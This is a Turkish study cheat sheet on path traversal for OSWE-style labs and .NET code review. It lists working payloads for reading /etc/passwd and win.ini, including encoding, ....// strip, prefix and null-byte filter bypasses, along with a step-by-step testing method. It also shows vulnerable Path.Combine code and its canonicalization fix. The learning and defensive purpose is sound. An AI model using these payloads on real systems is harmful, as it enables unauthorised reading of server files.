# Path Traversal Cheat Sheet (OSWE odaklı + .NET secure code review)

> **Kural:** Dosya adı alan parametreye `../` ile webroot dışına çık. Filtre varsa: encoding, non-recursive strip bypass, absolute path, null byte. Önleme = canonicalization + base dizin kontrolü (blacklist değil).

---

## 0. Tanım
Uygulama kullanıcı input'unu bir dosya yoluna gömüyor (`?filename=`, `?image=`, `?file=`, `?path=`). Saldırgan `../` ile dizin yukarı çıkıp **webroot dışındaki** dosyaları okur/yazar.

Hedefler: Linux `/etc/passwd`, Windows `C:\Windows\win.ini` (veya `..\..\..\windows\win.ini`).

---

## 1. Simple case
```
?filename=../../../etc/passwd
```
- **Kaç `../`?** Bilmene gerek yok — fazladan koy. `/` üstüne çıkılamaz, fazlalık yok sayılır. `../../../../../../etc/passwd` garanti.
- Windows: `..\..\..\windows\win.ini` (ters slash)

> **Lab (simple case):** `?filename=../../../etc/passwd`

---

## 2. Bypass teknikleri (filtre varsa)

### 2a. Absolute path (traversal sequences bloklu)
Filtre `../` arıyorsa, hiç `../` kullanma — mutlak yol ver:
```
?filename=/etc/passwd
```

### 2b. Non-recursive strip (`....//`)
Filtre `../`'yi **bir kez** siliyorsa (recursive değil), iç içe koy — silince geriye `../` kalır:
```
?filename=....//....//....//etc/passwd
```
`....//` → ortadaki `../` silinince → `../` kalır. ⭐ (akılda kalıcı)

### 2c. Superfluous URL-decode (double encoding)
Uygulama fazladan bir kez URL-decode yapıyorsa, `../`'yi **çift encode** et:
```
?filename=%252e%252e%252fetc/passwd
```
`%252e` → bir decode → `%2e` → iki decode → `.` ; yani `%252e%252e%252f` → `../`
(Tek encode: `%2e%2e%2f` = `../`)

### 2d. Start-of-path validation
Filtre path'in **beklenen bir prefix'le başlamasını** istiyorsa (örn. `/var/www/images/`), onunla başla sonra çık:
```
?filename=/var/www/images/../../../etc/passwd
```

### 2e. Extension validation + null byte
Filtre `.png`/`.jpg` ile **bitmesini** istiyorsa, **null byte** ile uzantıyı kes (eski PHP/C):
```
?filename=../../../etc/passwd%00.png
```
`%00` null byte → işletim sistemi string'i orada bitirir, `.png` yok sayılır.

---

## 3. Encoding varyasyonları (hepsini dene)
| Teknik | Örnek |
|--------|-------|
| Düz | `../` |
| URL-encode | `%2e%2e%2f` |
| Double URL-encode | `%252e%252e%252f` |
| Non-recursive bypass | `....//` veya `..././` |
| Ters slash (Windows) | `..\` , `%2e%2e%5c` |
| Null byte (uzantı bypass) | `%00.png` |

---

## 4. .NET / secure code review (mülakat)

Tehlikeli — kullanıcı input'u dosya yoluna gidiyor:
```csharp
// TEHLİKELİ
var path = Path.Combine(baseDir, userInput); // userInput = "../../etc/passwd"
return File.ReadAllBytes(path);
```
⚠️ `Path.Combine` traversal'ı engellemez — `userInput` mutlak yolsa baseDir'i bile ezer!

**Fix (canonicalization + base kontrolü):**
```csharp
var fullPath = Path.GetFullPath(Path.Combine(baseDir, userInput));
if (!fullPath.StartsWith(Path.GetFullPath(baseDir) + Path.DirectorySeparatorChar))
    throw new UnauthorizedAccessException();
```
- `Path.GetFullPath` → `../`'leri çözer (canonicalize)
- Sonra çözülmüş yolun **base dizin altında** olduğunu doğrula
- Ek: sadece **dosya adını** al (`Path.GetFileName(userInput)`) → dizin kısmını at
- **Allowlist** (sadece izinli dosyalar) blacklist'ten iyi

**Mülakat cümlesi:** *"Kullanıcı dosya adını path'e koyunca traversal olur. Path.Combine yetmez — mutlak yol baseDir'i ezer. Fix: Path.GetFullPath ile canonicalize edip sonucun base dizin altında olduğunu doğrularım; ya da Path.GetFileName ile sadece dosya adını alırım. Blacklist (../  filtreleme) encoding/null-byte ile aşılır."*

---

## 5. Metodoloji
1. Dosya adı/yolu alan parametreleri bul (`filename`, `file`, `path`, `image`, `doc`, `page`, `template`)
2. `../../../etc/passwd` ile dene (bolca `../`)
3. Filtre varsa sırayla: absolute path → URL-encode → double-encode → `....//` → start-of-path → null byte
4. Windows hedefte `..\` ve `win.ini`

---

## Çözülen lab'lar
- File path traversal, simple case (`../../../etc/passwd`)

## Referans (cheat sheet'te var, grind yok)
- Traversal sequences blocked → absolute path (`/etc/passwd`)
- Stripped non-recursively → `....//`
- Stripped with superfluous URL-decode → `%252e%252e%252f`
- Validation of start of path → `/var/www/images/../../../etc/passwd`
- Validation of file extension → null byte `%00.png`